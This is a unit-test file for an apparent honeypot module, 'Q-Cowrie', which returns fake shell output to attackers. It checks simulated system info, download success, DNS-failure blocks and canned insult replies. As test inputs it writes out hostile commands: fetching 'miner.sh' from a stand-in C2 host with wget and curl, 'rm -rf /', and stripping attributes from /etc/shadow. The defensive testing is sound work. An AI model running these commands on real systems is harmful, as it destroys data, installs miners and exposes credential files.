"""
Unit tests for Q-Cowrie Deception & Dynamic Response Module.
"""

import pytest

from q_cowrie.constants import (
    AttackState,
    AttackAction,
    ResponseMode,
    INSULT_RESPONSES,
)
from q_cowrie.response_handler import DeceptionResponseHandler


@pytest.fixture
def handler():
    # Disable real delays during testing for instant execution
    return DeceptionResponseHandler(enable_real_delays=False)


def test_allow_response_system_info(handler):
    uname_out = handler.generate_allow_response("uname -a")
    assert "Linux" in uname_out
    assert "Debian" in uname_out

    lscpu_out = handler.generate_allow_response("lscpu")
    assert "Architecture:" in lscpu_out
    assert "Model name:" in lscpu_out

    whoami_out = handler.generate_allow_response("whoami")
    assert "root" in whoami_out


def test_allow_response_download(handler):
    wget_out = handler.generate_allow_response("wget http://example.com/file.tar.gz")
    assert "200 OK" in wget_out
    assert "100%" in wget_out
    assert "saved" in wget_out


def test_block_response_dns_failure(handler):
    block_out = handler.generate_block_response("wget http://evil-c2.org/miner.sh")
    assert "Resolving evil-c2.org... failed: nodename nor servname provided, or not known." in block_out
    assert "wget: unable to resolve host address 'evil-c2.org'" in block_out

    curl_block = handler.generate_block_response("curl http://evil-c2.org/miner.sh")
    assert "Could not resolve host: evil-c2.org" in curl_block


def test_insult_responses(handler):
    chmod_insult = handler.generate_insult_response("chmod +x script.sh")
    assert chmod_insult.strip() == INSULT_RESPONSES["chmod"]

    top_insult = handler.generate_insult_response("top")
    assert top_insult.strip() == INSULT_RESPONSES["top"]

    rm_insult = handler.generate_insult_response("rm -rf /")
    assert rm_insult.strip() == INSULT_RESPONSES["rm"]

    chattr_insult = handler.generate_insult_response("chattr -ia /etc/shadow")
    assert chattr_insult.strip() == INSULT_RESPONSES["chattr"]


def test_respond_forced_mode(handler):
    mode, stdout, meta = handler.respond(
        command="chmod 777 /tmp/payload",
        state=AttackState.S2_ESTABLISH_FOOTHOLD,
        action=AttackAction.A3_MODIFY_SYSTEM_FILES,
        forced_mode=ResponseMode.INSULT
    )
    assert mode == ResponseMode.INSULT
    assert "Changing permissions" in stdout
